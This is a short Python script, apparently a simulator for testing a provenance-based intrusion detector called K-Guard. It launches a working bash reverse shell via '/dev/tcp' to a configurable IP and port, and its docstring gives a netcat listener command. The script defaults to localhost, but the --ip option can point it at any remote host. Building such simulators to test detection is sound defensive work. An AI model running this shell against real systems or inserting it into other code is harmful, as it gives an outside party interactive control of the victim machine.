#!/usr/bin/env python3
"""
K-Guard Reverse-Shell Simulator (bash /dev/tcp variant)

Separate process tree from revsh.py's Python dup2 approach: here a bash child
process does the redirect itself via /dev/tcp, so the EXECVE/CONNECTED_TO edges
in the provenance graph belong to /bin/bash, not to this Python process.

Requires a listener first, e.g.:
  nc -lvnp 9998
"""

import argparse
import os
import subprocess
import sys


def run(target_ip, target_port):
    print(f"[*] Starting bash /dev/tcp reverse shell simulation (PID: {os.getpid()})")
    print(f"[*] Target: {target_ip}:{target_port}")

    cmd = f"exec bash -i >& /dev/tcp/{target_ip}/{target_port} 0>&1"
    print(f"[*] Launching: bash -c '{cmd}'")

    try:
        # This bash process is what actually opens the socket and redirects its
        # own stdio onto it; it is a child of this script, not this script itself.
        subprocess.run(["bash", "-c", cmd])
    except FileNotFoundError:
        print("[-] bash not found on this system.")
        sys.exit(1)
    except Exception as e:
        print(f"[-] Error occurred: {e}")
        sys.exit(1)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="K-Guard bash /dev/tcp Reverse Shell Simulator")
    parser.add_argument("--ip", default="127.0.0.1", help="Destination IP (default: 127.0.0.1)")
    parser.add_argument("--port", type=int, default=9998, help="Destination Port (default: 9998)")
    args = parser.parse_args()
    run(args.ip, args.port)
